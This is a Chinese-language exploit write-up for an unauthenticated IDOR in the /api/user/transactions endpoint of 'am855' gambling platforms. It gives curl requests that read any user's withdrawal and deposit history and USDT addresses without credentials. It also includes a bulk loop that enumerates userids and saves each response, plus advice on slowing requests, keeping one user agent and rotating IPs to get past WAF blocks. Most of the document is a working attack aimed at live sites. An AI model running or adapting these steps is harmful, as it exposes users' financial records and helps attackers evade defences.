# am855 /api/user/transactions 未授权 IDOR 读他人资金流水

## 前置条件
- 目标为 am855 系彩票/博彩平台（自研 JSON API，路由 `/api/user/<action>?userid=<id>`，用户标识字段在响应里叫 `telegramid`）。
- 只需网络可达；**不需要任何账号 / Cookie / Authorization / 会话**。
- IP 直连 + 自签或 IP 证书时 curl 加 `-k`；全程固定同一条浏览器 UA（如 `$ARTEX_UA`），请求间隔 ≥3s 防封。

## 请求 / 命令
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
# 1) 命中：零凭据读任意 userid 的资金流水
curl -k -A "$UA" 'https://<HOST>/api/user/transactions?userid=10001'
# 2) 对照（证明是漏挂而非全站开放）：同站其它接口应 401
curl -k -A "$UA" 'https://<HOST>/api/user/info?userid=10001'
```

## 判据
- 成立：`/api/user/transactions` 返回 `HTTP 200`，`content-type: application/json`，body 形如
  ```json
  {"code":200,"data":[{"type":"withdrawal","id":1,"telegramid":"10001","amount":1000,"status":0,"way":"web","time":"2026/1/4 15:40:57","address":"<USDT收款地址>","transaction_id":null},
                      {"type":"recharge","id":3,"telegramid":"10001","amount":100000.036,"status":2,"way":"自动充值", ...}],
   "total":3,"page":1,"limit":20,"message":"获取成功"}
  ```
- 关键证据点：`telegramid` 回显的正是请求里的 `userid`，且含 withdrawal/recharge 的金额、状态、USDT 收款地址、时间 → 确认是「按 userid 读他人流水」而非返回自己数据。
- **必做对照**：`/api/user/info?userid=10001` 返回 `{"code":401,"message":"未登录"}`，说明鉴权层存在、只是 transactions 漏挂 → 定性为 IDOR/功能级越权，而不是全站未授权。
- 分页字段 `page` / `limit`(默认20) / `total` 可用于翻页全量拖取，`userid` 可自增枚举全站用户。

## 批量拖取（保守节奏）
```bash
for uid in $(seq 10000 10100); do
  curl -sk -A "$UA" "https://<HOST>/api/user/transactions?userid=$uid" -o "tx_$uid.json"
  sleep 3
done
# 过滤有效：grep -l '"code":200' tx_*.json 且 data 非空
```

## 失败时的常见原因
- 返回 `{"code":401,"message":"未登录"}`：该站该接口可能已补鉴权，或你打的是另一个同族但已修复的实例 → 换实例/停手，别再硬刷。
- 返回 404 / HTML（SPA 外壳或 nginx 默认页）：Host/端口不对，或该 IP 不是 am855 应用入口；先指纹 `/api/user/...` 是否有 JSON 路由。
- 返回 403 / 验证码 / 连接被重置：WAF 或 IP 封禁 → 降速、换出口 IP，保持 UA 一致。
- `total` 有值但 `data` 为空：目标 userid 不存在或该用户无流水；用 `message`/`code` 区分，不要误判为漏洞失效。
- 结果与预期一致但金额/地址全是占位符：可能是 mock/演示数据，需再换 userid 交叉确认是真实业务数据。